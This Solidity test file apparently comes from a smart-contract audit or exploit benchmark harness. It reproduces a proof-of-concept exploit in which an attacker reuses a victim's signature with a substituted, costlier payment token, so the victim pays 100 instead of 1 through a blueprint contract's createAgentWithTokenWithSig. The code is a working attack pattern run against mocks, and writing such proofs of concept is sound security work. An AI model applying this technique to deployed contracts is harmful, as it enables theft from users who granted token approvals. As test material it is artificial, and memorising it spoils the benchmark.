// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L13_r1 is ExhibitHarness {
    MockERC20 internal expensive;
    address internal victim;
    address internal attacker;
    bytes32 internal pid;
    string internal proposal = "proposal";
    string internal url = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setup();

        bytes memory sig = _sign();
        uint256 beforeBal = expensive.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(expensive), sig
        );

        uint256 afterBal = expensive.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100, "victim did not pay substituted token cost");

        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
    }

    function _setup() private {
        expensive = new MockERC20();
        address cheap = address(mockToken);
        address exp = address(expensive);

        blueprint.addPaymentAddress(cheap);
        blueprint.addPaymentAddress(exp);
        blueprint.setCreateAgentTokenCost(cheap, 1);
        blueprint.setCreateAgentTokenCost(exp, 100);

        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(exp);

        mockToken.mint(victim, 1000);
        expensive.mint(victim, 1000);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensive.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        pid = keccak256("project");
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
